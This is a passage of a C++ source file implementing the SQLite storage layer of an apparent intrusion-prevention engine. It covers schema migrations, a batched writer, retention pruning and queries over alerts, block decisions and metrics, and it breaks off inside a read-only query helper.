// SPDX-License-Identifier: MIT
#include "storage.h"

#include <sys/statvfs.h>
#include <unistd.h>

#include <stdexcept>
#include <iostream>
#include <fstream>
#include <sstream>
#include <algorithm>
#include <cctype>
#include <climits>
#include <ctime>
#include <stdexcept>
#include <nlohmann/json.hpp>
#include "event_time.h"
#include "logger.h"

namespace {
// Unix ms for a row: the event time if known, else its ISO string, else now.
int64_t row_ms(int64_t known, const std::string& iso) {
    if (known > 0) return known;
    if (!iso.empty()) {
        int64_t t = evtime::parse_iso8601(iso);
        if (t > 0) return t;
    }
    return evtime::now_ms();
}

bool has_column(sqlite3* db, const char* table, const char* column) {
    std::string sql = std::string("PRAGMA table_info(") + table + ")";
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db, sql.c_str(), -1, &st, nullptr) != SQLITE_OK) return false;
    bool found = false;
    while (sqlite3_step(st) == SQLITE_ROW) {
        const unsigned char* name = sqlite3_column_text(st, 1);
        if (name && std::string(reinterpret_cast<const char*>(name)) == column) found = true;
    }
    sqlite3_finalize(st);
    return found;
}

void exec_or_throw(sqlite3* db, const std::string& sql) {
    char* err = nullptr;
    if (sqlite3_exec(db, sql.c_str(), nullptr, nullptr, &err) != SQLITE_OK) {
        std::string e = err ? err : "unknown error";
        sqlite3_free(err);
        throw std::runtime_error("sqlite: " + e + " (sql: " + sql.substr(0, 120) + ")");
    }
}

// Export bounds: ISO 8601, a bare date, or Unix seconds. Empty = open.
int64_t parse_bound_ms(const std::string& s, bool upper) {
    if (s.empty()) return upper ? INT64_MAX : INT64_MIN;
    bool digits = true;
    for (char c : s) digits = digits && std::isdigit(static_cast<unsigned char>(c));
    if (digits && s.size() <= 12) return std::stoll(s) * 1000;
    int64_t t = evtime::parse_iso8601(s);
    if (t == 0 && s.size() == 10) t = evtime::parse_iso8601(s + "T00:00:00Z");
    if (t == 0) throw std::invalid_argument("bad time bound '" + s + "' (use ISO 8601, YYYY-MM-DD or Unix seconds)");
    return t;
}
}  // namespace

Storage::Storage(const std::string& db_path, std::size_t queue_limit) : queue_limit_(queue_limit) {
    const auto slash = db_path.rfind('/');
    dir_ = slash == std::string::npos ? "." : db_path.substr(0, slash == 0 ? 1 : slash);
    open_db(db_path, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE);
    exec_schema();
    migrate();
    prepare_statements();
    check_free_space();
}

Storage::Storage(const std::string& db_path, ReadOnly) : queue_limit_(kDefaultQueueLimit) {
    open_db(db_path, SQLITE_OPEN_READONLY);
    sqlite3_busy_timeout(db_.get(), 5000);
    int version = 0;
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db_.get(), "PRAGMA user_version", -1, &st, nullptr) == SQLITE_OK) {
        if (sqlite3_step(st) == SQLITE_ROW) version = sqlite3_column_int(st, 0);
        sqlite3_finalize(st);
    }
    if (version < kSchemaVersion) {
        throw std::runtime_error(db_path + " is not set up yet (schema " + std::to_string(version) + ", need " +
                                 std::to_string(kSchemaVersion) + "): start the engine once");
    }
    prepare_statements();
}

void Storage::open_db(const std::string& db_path, int flags) {
    sqlite3* db_raw = nullptr;
    const int rc = sqlite3_open_v2(db_path.c_str(), &db_raw, flags, nullptr);
    db_.reset(db_raw);  // freed even when opening failed
    if (rc != SQLITE_OK) {
        throw std::runtime_error("cannot open " + db_path + ": " +
                                 (db_raw ? sqlite3_errmsg(db_raw) : sqlite3_errstr(rc)));
    }
    char name[256] = {};
    host_ = gethostname(name, sizeof name - 1) == 0 && name[0] ? name : "local";
    if (!(flags & SQLITE_OPEN_READONLY)) {
        // Keep the -wal and -shm files when the engine closes the database.
        // local-api runs as another user with read access only, and SQLite
        // can only read a WAL database without write access if they exist.
        int persist = 1;
        sqlite3_file_control(db_.get(), "main", SQLITE_FCNTL_PERSIST_WAL, &persist);
    }
}

void Storage::prepare_statements() {
    // sqlite3_prepare_v2 can fail (e.g. a future migration forgetting a
    // column/table), and an unchecked failure leaves the corresponding
    // StmtPtr holding a null sqlite3_stmt* - which sqlite3_bind_text/
    // sqlite3_reset in the matching method would then be handed directly,
    // most likely crashing rather than failing with a clear error. This
    // wrapper fails fast, at construction, with the actual sqlite error
    // message instead.
    auto prepare = [this](const char* sql) {
        sqlite3_stmt* stmt = nullptr;
        if (sqlite3_prepare_v2(db_.get(), sql, -1, &stmt, nullptr) != SQLITE_OK) {
            throw std::runtime_error("failed to prepare statement: " +
                                      std::string(sqlite3_errmsg(db_.get())) +
                                      " (sql: " + std::string(sql) + ")");
        }
        return stmt;
    };

    insert_event_stmt_.reset(prepare(
        "INSERT INTO events(ts, source, type, src_ip, user, severity, ts_ms, detail, host, score) "
        "VALUES(?, ?, ?, ?, ?, ?, ?, ?, ?, ?)"));

    insert_alert_stmt_.reset(prepare(
        "INSERT INTO alerts(ts, rule, src_ip, severity, mitre, action, block_seconds, label, ts_ms, host) "
        "VALUES(?, ?, ?, ?, ?, ?, ?, ?, ?, ?)"));

    insert_action_stmt_.reset(prepare(
        "INSERT INTO actions(ts, src_ip, action, reason, ts_ms) VALUES(?, ?, ?, ?, ?)"));

    get_alerts_stmt_.reset(prepare(
        "SELECT a.ts, a.rule, a.src_ip, a.action, a.label, o.offense_count FROM alerts a "
        "LEFT JOIN offenders o ON a.src_ip = o.ip ORDER BY a.id DESC LIMIT ?"));

    insert_metrics_stmt_.reset(prepare(
        "INSERT INTO metrics(ts, dropped, passed, tcp, udp, icmp, other, syn_limit, engine_mode) VALUES(?, ?, ?, ?, ?, ?, ?, ?, ?)"));

    delete_metrics_stmt_.reset(prepare("DELETE FROM metrics WHERE ts < ?"));

    get_offense_stmt_.reset(prepare(
        "SELECT offense_count, last_offense FROM offenders WHERE ip = ?"));

    record_offense_stmt_.reset(prepare(
        "INSERT INTO offenders(ip, offense_count, last_offense) VALUES(?, 1, ?) "
        "ON CONFLICT(ip) DO UPDATE SET offense_count = offense_count + 1, last_offense = ?"));

    reset_offense_stmt_.reset(prepare("UPDATE offenders SET offense_count = 0 WHERE ip = ?"));

    insert_decision_stmt_.reset(prepare(
        "INSERT INTO decisions(ts, ip, action, reason, rule, expires_at_unix, ttl_seconds, host, ts_ms) "
        "VALUES(strftime('%Y-%m-%dT%H:%M:%SZ', 'now'), ?, ?, ?, ?, ?, ?, ?, ?)"));

    // Latest row per IP wins; only a still-active "block" is served.
    get_active_decisions_stmt_.reset(prepare(
        "SELECT ip, reason, rule, expires_at_unix, ttl_seconds, host FROM ("
        "  SELECT ip, action, reason, rule, expires_at_unix, ttl_seconds, host,"
        "         ROW_NUMBER() OVER (PARTITION BY ip ORDER BY id DESC) AS rn"
        "  FROM decisions"
        ") WHERE rn = 1 AND action = 'block' AND (expires_at_unix = 0 OR expires_at_unix > ?)"));

    // Same latest-row-wins query the live dashboard already uses
    // (dashboard/app.py) - GET /metrics reports the same numbers the
    // showcase UI shows, not a second, potentially-drifting source of
    // truth for the same data.
    get_latest_metrics_stmt_.reset(prepare(
        "SELECT ts, dropped, passed, tcp, udp, icmp, other, syn_limit, engine_mode "
        "FROM metrics ORDER BY ts DESC, rowid DESC LIMIT 1"));

    // Rows ever written, not rows still kept: AUTOINCREMENT's high-water
    // mark never goes down when old rows are pruned, as a counter must not.
    count_alerts_stmt_.reset(prepare("SELECT COALESCE((SELECT seq FROM sqlite_sequence WHERE name = 'alerts'), 0)"));
    count_events_stmt_.reset(prepare("SELECT COALESCE((SELECT seq FROM sqlite_sequence WHERE name = 'events'), 0)"));
    get_counters_stmt_.reset(prepare("SELECT name, value, ts FROM engine_counters ORDER BY name"));
}

void Storage::exec_schema() {
    const char* schema = R"(
        PRAGMA journal_mode=WAL;
        PRAGMA synchronous=NORMAL;
        PRAGMA busy_timeout=5000;
        CREATE TABLE IF NOT EXISTS events (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ts TEXT, source TEXT, type TEXT, src_ip TEXT, user TEXT, severity INTEGER
        );
        CREATE TABLE IF NOT EXISTS alerts (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ts TEXT, rule TEXT, src_ip TEXT, severity TEXT, mitre TEXT, action TEXT, block_seconds INTEGER, label TEXT
        );
        CREATE TABLE IF NOT EXISTS actions (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ts TEXT, src_ip TEXT, action TEXT, reason TEXT
        );
        CREATE TABLE IF NOT EXISTS metrics (
            ts INTEGER, dropped INTEGER, passed INTEGER, tcp INTEGER, udp INTEGER, icmp INTEGER, other INTEGER
        );
        CREATE TABLE IF NOT EXISTS offenders (
            ip TEXT PRIMARY KEY,
            offense_count INTEGER,
            last_offense INTEGER
        );
        CREATE TABLE IF NOT EXISTS decisions (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ts TEXT, ip TEXT, action TEXT, reason TEXT, rule TEXT,
            expires_at_unix INTEGER, ttl_seconds INTEGER, host TEXT
        );
    )";
    char* err = nullptr;
    if (sqlite3_exec(db_.get(), schema, nullptr, nullptr, &err) != SQLITE_OK) {
        std::string e = err;
        sqlite3_free(err);
        throw std::runtime_error("sqlite schema error: " + e);
    }

    // Attempt to add label column for backwards compatibility
    sqlite3_exec(db_.get(), "ALTER TABLE alerts ADD COLUMN label TEXT", nullptr, nullptr, nullptr);
    sqlite3_exec(db_.get(), "ALTER TABLE metrics ADD COLUMN syn_limit INTEGER DEFAULT 200", nullptr, nullptr, nullptr);
    // Which host raised the alert, for multi-host export; the default
    // keeps existing single-host rows meaningful without a backfill.
    sqlite3_exec(db_.get(), "ALTER TABLE alerts ADD COLUMN host TEXT DEFAULT 'local'", nullptr, nullptr, nullptr);
    sqlite3_exec(db_.get(), "ALTER TABLE events ADD COLUMN host TEXT DEFAULT 'local'", nullptr, nullptr, nullptr);
}

// Schema v2: every history table gets an integer ts_ms
// (Unix ms, UTC) next to the human-readable ts text, backfilled from ts for
// existing rows, plus the indexes the dashboard, the Local API and pruning
// query by. The ts text column stays so existing readers keep working.
void Storage::migrate() {
    sqlite3* db = db_.get();
    exec_or_throw(db, "BEGIN IMMEDIATE");
    try {
        int version = 0;
        sqlite3_stmt* st = nullptr;
        if (sqlite3_prepare_v2(db, "PRAGMA user_version", -1, &st, nullptr) == SQLITE_OK) {
            if (sqlite3_step(st) == SQLITE_ROW) version = sqlite3_column_int(st, 0);
            sqlite3_finalize(st);
        }
        if (version < 2) {
            for (const char* t : {"events", "alerts", "actions", "decisions"}) {
                if (!has_column(db, t, "ts_ms")) {
                    exec_or_throw(db, std::string("ALTER TABLE ") + t + " ADD COLUMN ts_ms INTEGER");
                }
                exec_or_throw(db, std::string("UPDATE ") + t +
                                      " SET ts_ms = CAST(ROUND((julianday(ts) - 2440587.5) * 86400000.0) AS INTEGER)"
                                      " WHERE ts_ms IS NULL AND julianday(ts) IS NOT NULL");
            }
        }
        exec_or_throw(db, R"(
            CREATE INDEX IF NOT EXISTS idx_events_ts      ON events(ts_ms);
            CREATE INDEX IF NOT EXISTS idx_events_ip_ts   ON events(src_ip, ts_ms);
            CREATE INDEX IF NOT EXISTS idx_alerts_ts      ON alerts(ts_ms);
            CREATE INDEX IF NOT EXISTS idx_alerts_ip_ts   ON alerts(src_ip, ts_ms);
            CREATE INDEX IF NOT EXISTS idx_actions_ts     ON actions(ts_ms);
            CREATE INDEX IF NOT EXISTS idx_actions_ip_ts  ON actions(src_ip, ts_ms);
            CREATE INDEX IF NOT EXISTS idx_decisions_ip   ON decisions(ip, id);
            CREATE INDEX IF NOT EXISTS idx_decisions_ts   ON decisions(ts_ms);
            CREATE INDEX IF NOT EXISTS idx_metrics_ts     ON metrics(ts);
        )");
        // v3: what matched (libinjection fingerprint, traversal reason, ...)
        if (!has_column(db, "events", "detail")) exec_or_throw(db, "ALTER TABLE events ADD COLUMN detail TEXT");
        // v4: metrics.xdp_mode held the engine's mode (ENFORCE/DETECT/OFFLINE),
        // not anything about XDP, so it is now engine_mode; and the engine's
        // own counters (lost kernel events, dropped rows, ...) get a table.
        if (!has_column(db, "metrics", "engine_mode")) {
            exec_or_throw(db, has_column(db, "metrics", "xdp_mode")
                                  ? "ALTER TABLE metrics RENAME COLUMN xdp_mode TO engine_mode"
                                  : "ALTER TABLE metrics ADD COLUMN engine_mode TEXT DEFAULT 'unknown'");
        }
        exec_or_throw(db, R"(
            CREATE TABLE IF NOT EXISTS engine_counters (
                name TEXT PRIMARY KEY, value INTEGER NOT NULL, ts INTEGER NOT NULL
            );
        )");
        // v5: an event's points for `sum: score` rules (to rebuild their
        // counts after a restart), and each address's risk across services.
        if (!has_column(db, "events", "score")) exec_or_throw(db, "ALTER TABLE events ADD COLUMN score INTEGER DEFAULT 1");
        exec_or_throw(db, R"(
            CREATE TABLE IF NOT EXISTS risk (
                ip TEXT PRIMARY KEY, score REAL NOT NULL, updated_ms INTEGER NOT NULL,
                ssh_ms INTEGER NOT NULL DEFAULT 0, web_ms INTEGER NOT NULL DEFAULT 0,
                dns_ms INTEGER NOT NULL DEFAULT 0, net_ms INTEGER NOT NULL DEFAULT 0,
                cross_ms INTEGER NOT NULL DEFAULT 0, alerts INTEGER NOT NULL DEFAULT 0, last_rule TEXT
            );
            CREATE INDEX IF NOT EXISTS idx_risk_updated ON risk(updated_ms);
        )");
        // v6: services from rule packs.
        for (const char* c : {"mail_ms", "app_ms", "db_ms"}) {
            if (!has_column(db, "risk", c)) {
                exec_or_throw(db, std::string("ALTER TABLE risk ADD COLUMN ") + c + " INTEGER NOT NULL DEFAULT 0");
            }
        }
        // v7: blocklists (lists.h), served to bouncers by local-api's /lists.
        exec_or_throw(db, R"(
            CREATE TABLE IF NOT EXISTS list_entries (
                list TEXT NOT NULL, range TEXT NOT NULL, PRIMARY KEY(list, range)
            ) WITHOUT ROWID;
            CREATE TABLE IF NOT EXISTS list_state (
                id INTEGER PRIMARY KEY CHECK (id = 1), version INTEGER NOT NULL
            );
            INSERT OR IGNORE INTO list_state(id, version) VALUES (1, 0);
        )");
        // v8: port blocks and slow-downs (ScopedDecision).
        exec_or_throw(db, R"(
            CREATE TABLE IF NOT EXISTS scoped_decisions (
                id INTEGER PRIMARY KEY AUTOINCREMENT, ts_ms INTEGER NOT NULL,
                ip TEXT NOT NULL, action TEXT NOT NULL, ports TEXT NOT NULL DEFAULT '',
                rate INTEGER NOT NULL DEFAULT 0, reason TEXT, rule TEXT,
                expires_at_unix INTEGER NOT NULL, ttl_seconds INTEGER NOT NULL, host TEXT
            );
            CREATE INDEX IF NOT EXISTS idx_scoped_ip ON scoped_decisions(ip, id);
            CREATE INDEX IF NOT EXISTS idx_scoped_ts ON scoped_decisions(ts_ms);
        )");
        if (version < kSchemaVersion) {
            exec_or_throw(db, "PRAGMA user_version = " + std::to_string(kSchemaVersion));
        }
        exec_or_throw(db, "COMMIT");
    } catch (...) {
        sqlite3_exec(db, "ROLLBACK", nullptr, nullptr, nullptr);
        throw;
    }
}

Storage::~Storage() {
    {
        std::lock_guard<std::mutex> l(q_mutex_);
        stopping_ = true;
    }
    q_cv_.notify_all();
    if (writer_.joinable()) writer_.join();
}

void Storage::enqueue(QueuedRow row) {
    if (low_disk_.load(std::memory_order_relaxed) && !std::holds_alternative<ActionRecord>(row)) {
        skipped_.fetch_add(1);
        return;
    }
    {
        std::lock_guard<std::mutex> l(q_mutex_);
        if (queue_.size() >= queue_limit_) {
            dropped_.fetch_add(1);
            return;
        }
        queue_.push_back(std::move(row));
        enqueued_seq_++;
        if (!writer_.joinable()) writer_ = std::thread([this] { writer_loop(); });
    }
    q_cv_.notify_one();
}

void Storage::flush() {
    std::unique_lock<std::mutex> l(q_mutex_);
    const uint64_t target = enqueued_seq_;
    q_done_cv_.wait(l, [&] { return written_seq_ >= target; });
}

void Storage::writer_loop() {
    constexpr std::size_t kBatch = 1024;
    // First prune a minute after start, then once a minute. Retention is by
    // event time, so rows older than the policy go on the next prune.
    int64_t last_prune = evtime::now_ms();
    int64_t last_space_check = 0;
    std::vector<QueuedRow> batch;
    batch.reserve(kBatch);
    for (;;) {
        {
            std::unique_lock<std::mutex> l(q_mutex_);
            q_cv_.wait_for(l, std::chrono::seconds(1), [&] { return stopping_ || !queue_.empty(); });
            if (queue_.empty() && stopping_) return;
            while (!queue_.empty() && batch.size() < kBatch) {
                batch.push_back(std::move(queue_.front()));
                queue_.pop_front();
            }
        }
        const int64_t now = evtime::now_ms();
        {
            std::lock_guard<std::mutex> db_lock(db_mutex_);
            if (!batch.empty()) {
                sqlite3_exec(db_.get(), "BEGIN", nullptr, nullptr, nullptr);
                for (const auto& row : batch) write_row_locked(row);
                if (sqlite3_exec(db_.get(), "COMMIT", nullptr, nullptr, nullptr) != SQLITE_OK) {
                    xlog::error("STORAGE", std::string("batch commit failed: ") + sqlite3_errmsg(db_.get()));
                    sqlite3_exec(db_.get(), "ROLLBACK", nullptr, nullptr, nullptr);
                } else {
                    written_.fetch_add(batch.size());
                }
            }
            if (now - last_prune >= 60000) {
                last_prune = now;
                prune_locked(now);
            }
        }
        if (now - last_space_check >= 10000) {
            last_space_check = now;
            check_free_space();
        }
        {
            std::lock_guard<std::mutex> l(q_mutex_);
            written_seq_ += batch.size();
        }
        batch.clear();
        q_done_cv_.notify_all();
    }
}

void Storage::write_row_locked(const QueuedRow& row) {
    if (const Event* e = std::get_if<Event>(&row)) {
        sqlite3_stmt* st = insert_event_stmt_.get();
        sqlite3_reset(st);
        sqlite3_bind_text(st, 1, e->ts_iso.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 2, e->source.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 3, e->type.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 4, e->src_ip.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 5, e->user.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_int(st, 6, e->severity);
        sqlite3_bind_int64(st, 7, row_ms(e->event_time_ms, e->ts_iso));
        sqlite3_bind_text(st, 8, e->detail.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 9, host_.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_int(st, 10, e->score);
        sqlite3_step(st);
        sqlite3_reset(st);
    } else if (const Alert* a = std::get_if<Alert>(&row)) {
        sqlite3_stmt* st = insert_alert_stmt_.get();
        sqlite3_reset(st);
        sqlite3_bind_text(st, 1, a->ts_iso.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 2, a->rule.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 3, a->src_ip.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 4, a->severity.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 5, a->mitre.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 6, a->action.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_int(st, 7, a->block_seconds);
        sqlite3_bind_text(st, 8, a->label.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_int64(st, 9, row_ms(a->ts_ms, a->ts_iso));
        sqlite3_bind_text(st, 10, host_.c_str(), -1, SQLITE_STATIC);
        sqlite3_step(st);
        sqlite3_reset(st);
    } else if (const ActionRecord* act = std::get_if<ActionRecord>(&row)) {
        sqlite3_stmt* st = insert_action_stmt_.get();
        sqlite3_reset(st);
        sqlite3_bind_text(st, 1, act->ts_iso.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 2, act->src_ip.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 3, act->action.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_text(st, 4, act->reason.c_str(), -1, SQLITE_STATIC);
        sqlite3_bind_int64(st, 5, row_ms(0, act->ts_iso));
        sqlite3_step(st);
        sqlite3_reset(st);
    }
}

long long Storage::prune(int64_t now_ms) {
    flush();
    std::lock_guard<std::mutex> l(db_mutex_);
    return prune_locked(now_ms);
}

long long Storage::prune_locked(int64_t now_ms) {
    sqlite3* db = db_.get();
    long long deleted = 0;
    auto run = [&](const char* sql, int64_t a, int64_t b = 0, bool two = false) {
        sqlite3_stmt* st = nullptr;
        if (sqlite3_prepare_v2(db, sql, -1, &st, nullptr) != SQLITE_OK) return;
        sqlite3_bind_int64(st, 1, a);
        if (two) sqlite3_bind_int64(st, 2, b);
        if (sqlite3_step(st) == SQLITE_DONE) deleted += sqlite3_changes(db);
        sqlite3_finalize(st);
    };
    run("DELETE FROM events WHERE ts_ms < ?", now_ms - retention_.events_ms);
    run("DELETE FROM alerts WHERE ts_ms < ?", now_ms - retention_.alerts_ms);
    run("DELETE FROM actions WHERE ts_ms < ?", now_ms - retention_.actions_ms);
    // Old decisions go, except the row that is currently enforcing a block
    // for its IP (latest row per IP, a block, not yet expired or permanent).
    run("DELETE FROM scoped_decisions WHERE ts_ms < ?1 AND id NOT IN ("
        "  SELECT id FROM ("
        "    SELECT id, action, expires_at_unix,"
        "           ROW_NUMBER() OVER (PARTITION BY ip ORDER BY id DESC) AS rn"
        "    FROM scoped_decisions)"
        "  WHERE rn = 1 AND action != 'unscope' AND (expires_at_unix = 0 OR expires_at_unix > ?2))",
        now_ms - retention_.decisions_ms, now_ms / 1000, true);
    run("DELETE FROM decisions WHERE ts_ms < ?1 AND id NOT IN ("
        "  SELECT id FROM ("
        "    SELECT id, action, expires_at_unix,"
        "           ROW_NUMBER() OVER (PARTITION BY ip ORDER BY id DESC) AS rn"
        "    FROM decisions)"
        "  WHERE rn = 1 AND action = 'block' AND (expires_at_unix = 0 OR expires_at_unix > ?2))",
        now_ms - retention_.decisions_ms, now_ms / 1000, true);
    // Offense counts reset after offenders_ms anyway (get_offense_count).
    run("DELETE FROM offenders WHERE last_offense < ?", (now_ms - retention_.offenders_ms) / 1000);
    run("DELETE FROM risk WHERE updated_ms < ?", now_ms - retention_.offenders_ms);
    return deleted + trim_to_size_locked();
}

// Bytes of data in the file: pages in use (freed pages are reused, so the
// file itself stops growing once rows are deleted).
static int64_t used_bytes(sqlite3* db) {
    auto pragma = [&](const char* sql) {
        int64_t v = 0;
        sqlite3_stmt* st = nullptr;
        if (sqlite3_prepare_v2(db, sql, -1, &st, nullptr) == SQLITE_OK && sqlite3_step(st) == SQLITE_ROW) {
            v = sqlite3_column_int64(st, 0);
        }
        sqlite3_finalize(st);
        return v;
    };
    return (pragma("PRAGMA page_count") - pragma("PRAGMA freelist_count")) * pragma("PRAGMA page_size");
}

long long Storage::trim_to_size_locked() {
    sqlite3* db = db_.get();
    if (retention_.max_bytes <= 0 || used_bytes(db) <= retention_.max_bytes) return 0;
    // Down to 90%, oldest first: events, then actions, then alerts. In
    // batches of 1,000, so it stops close to the target rather than up to
    // a whole batch past it.
    const int64_t target = retention_.max_bytes / 10 * 9;
    long long deleted = 0;
    for (const char* table : {"events", "actions", "alerts"}) {
        const std::string sql = std::string("DELETE FROM ") + table + " WHERE id IN (SELECT id FROM " + table +
                                " ORDER BY id LIMIT 1000)";
        while (used_bytes(db) > target) {
            if (sqlite3_exec(db, sql.c_str(), nullptr, nullptr, nullptr) != SQLITE_OK) break;
            const int n = sqlite3_changes(db);
            if (n == 0) break;
            deleted += n;
        }
        if (used_bytes(db) <= target) break;
    }
    xlog::warn("STORAGE", "database over its size limit (" + std::to_string(retention_.max_bytes >> 20) +
                              " MB): removed the " + std::to_string(deleted) + " oldest history rows");
    return deleted;
}

void Storage::check_free_space() {
    struct statvfs fs{};
    if (dir_.empty() || statvfs(dir_.c_str(), &fs) != 0) return;
    const int64_t free_bytes = static_cast<int64_t>(fs.f_bavail) * static_cast<int64_t>(fs.f_frsize);
    int64_t min_free = 0;
    {
        std::lock_guard<std::mutex> l(db_mutex_);
        min_free = retention_.min_free_bytes;
    }
    const bool low = free_bytes < min_free;
    if (low != low_disk_.exchange(low)) {
        if (low) {
            xlog::warn("STORAGE", "only " + std::to_string(free_bytes >> 20) + " MB free next to the database: " +
                                      "not storing events or alerts until there is more (decisions still stored)");
        } else {
            xlog::info("STORAGE", "free space is back; storing events and alerts again");
        }
    }
}

void Storage::insert_event(const Event& e) { enqueue(e); }
void Storage::insert_alert(const Alert& a) { enqueue(a); }
void Storage::insert_action(const ActionRecord& act) {
    if (action_observer_) action_observer_(act);
    enqueue(act);
}

void Storage::print_history(const std::string& ip, int limit, std::function<void(const std::string&)> out) {
    flush();
    std::lock_guard<std::mutex> lock(db_mutex_);
    auto run = [&](const char* sql, const char* heading, auto format) {
        sqlite3_stmt* raw = nullptr;
        if (sqlite3_prepare_v2(db_.get(), sql, -1, &raw, nullptr) != SQLITE_OK) return;
        StmtPtr st(raw);
        sqlite3_bind_text(st.get(), 1, ip.c_str(), -1, SQLITE_TRANSIENT);
        sqlite3_bind_int(st.get(), 2, limit);
        out(heading);
        int n = 0;
        while (sqlite3_step(st.get()) == SQLITE_ROW) {
            auto col = [&](int i) {
                const unsigned char* t = sqlite3_column_text(st.get(), i);
                return t ? std::string(reinterpret_cast<const char*>(t)) : std::string();
            };
            out("  [" + col(0) + "] " + format(col));
            n++;
        }
        if (n == 0) out("  (none)");
    };
    run("SELECT ts, rule, action, label FROM alerts WHERE src_ip = ? ORDER BY id DESC LIMIT ?", "Alerts:",
        [](auto col) {
            std::string s = col(1) + " (" + col(2) + ")";
            if (!col(3).empty()) s += " label " + col(3);
            return s;
        });
    run("SELECT ts, type, user, detail FROM events WHERE src_ip = ? ORDER BY id DESC LIMIT ?", "Events:",
        [](auto col) {
            std::string s = col(1);
            if (!col(2).empty()) s += " user " + col(2);
            if (!col(3).empty()) s += ": " + col(3).substr(0, 120);
            return s;
        });
}

void Storage::print_last_alerts(int limit, std::function<void(const std::string&)> out) {
    flush();
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_reset(get_alerts_stmt_.get());
    sqlite3_bind_int(get_alerts_stmt_.get(), 1, limit);
    
    int count = 0;
    while (sqlite3_step(get_alerts_stmt_.get()) == SQLITE_ROW) {
        const unsigned char* ts = sqlite3_column_text(get_alerts_stmt_.get(), 0);
        const unsigned char* rule = sqlite3_column_text(get_alerts_stmt_.get(), 1);
        const unsigned char* ip = sqlite3_column_text(get_alerts_stmt_.get(), 2);
        const unsigned char* action = sqlite3_column_text(get_alerts_stmt_.get(), 3);
        const unsigned char* label = sqlite3_column_text(get_alerts_stmt_.get(), 4);
        int offense = sqlite3_column_type(get_alerts_stmt_.get(), 5) != SQLITE_NULL ? sqlite3_column_int(get_alerts_stmt_.get(), 5) : 0;
        
        std::string line = "  [" + std::string(ts ? (const char*)ts : "") + "] " +
                           std::string(rule ? (const char*)rule : "") + " | IP: " +
                           std::string(ip ? (const char*)ip : "") + " | Action: " +
                           std::string(action ? (const char*)action : "");
                  
        if (label && label[0]) line += " | Label: " + std::string((const char*)label);
        if (offense > 0) line += " | Offense: " + std::to_string(offense);
        
        out(line);
        count++;
    }
    if (count == 0) {
        out("  (no alerts found)");
    }
}

void Storage::insert_metrics(uint64_t ts, uint64_t dropped, uint64_t passed, uint64_t tcp, uint64_t udp,
                             uint64_t icmp, uint64_t other, int syn_limit, const std::string& engine_mode) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    
    // Insert new metrics
    sqlite3_reset(insert_metrics_stmt_.get());
    sqlite3_bind_int64(insert_metrics_stmt_.get(), 1, ts);
    sqlite3_bind_int64(insert_metrics_stmt_.get(), 2, dropped);
    sqlite3_bind_int64(insert_metrics_stmt_.get(), 3, passed);
    sqlite3_bind_int64(insert_metrics_stmt_.get(), 4, tcp);
    sqlite3_bind_int64(insert_metrics_stmt_.get(), 5, udp);
    sqlite3_bind_int64(insert_metrics_stmt_.get(), 6, icmp);
    sqlite3_bind_int64(insert_metrics_stmt_.get(), 7, other);
    sqlite3_bind_int(insert_metrics_stmt_.get(), 8, syn_limit);
    sqlite3_bind_text(insert_metrics_stmt_.get(), 9, engine_mode.c_str(), -1, SQLITE_STATIC);
    if (sqlite3_step(insert_metrics_stmt_.get()) != SQLITE_DONE) {
        xlog::error("STORAGE", std::string("metrics insert failed: ") + sqlite3_errmsg(db_.get()));
    }
    
    // Delete old metrics (> 1 hour old)
    uint64_t cutoff = ts - 3600;
    sqlite3_reset(delete_metrics_stmt_.get());
    sqlite3_bind_int64(delete_metrics_stmt_.get(), 1, cutoff);
    sqlite3_step(delete_metrics_stmt_.get());
}

nlohmann::json Storage::query_rows(const std::string& sql, const std::vector<QueryArg>& args) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* raw = nullptr;
    const char* tail = nullptr;
    if (sqlite3_prepare_v2(db_.get(), sql.c_str(), -1, &raw, &tail) != SQLITE_OK) {
        throw std::runtime_error(std::string("query failed: ") + sqlite3_errmsg(db_.get()));
    }
    StmtPtr st{raw};
    if (!sqlite3_stmt_readonly(raw)) throw std::runtime_error("query_rows only runs read-only queries");
    if (tail && std::string(tail).find_first_not_of(" \t\r\n;") != std::string::npos) {
        throw std::runtime_error("query_rows runs one statement");
    }
    for (std::size_t i = 0; i < args.size(); ++i) {
        const int idx = static_cast<int>(i) + 1;
        if (const auto* n = std::get_if<int64_t>(&args[i])) sqlite3_bind_int64(raw, idx, *n);
        else sqlite3_bind_text(raw, idx, std::get<std::string>(args[i]).c_str(), -1, SQLITE_TRANSIENT);
    }
    nlohmann::json rows = nlohmann::json::array();
    const int cols = sqlite3_column_count(raw);
    int rc;
    while ((rc = sqlite3_step(raw)) == SQLITE_ROW) {
        nlohmann::json row = nlohmann::json::object();
        for (int c = 0; c < cols; ++c) {
            const char* name = sqlite3_column_name(raw, c);
            switch (sqlite3_column_type(raw, c)) {
                case SQLITE_INTEGER: row[name] = sqlite3_column_int64(raw, c); break;
                case SQLITE_FLOAT: row[name] = sqlite3_column_double(raw, c); break;
                case SQLITE_NULL: row[name] = nullptr; break;
                default: {
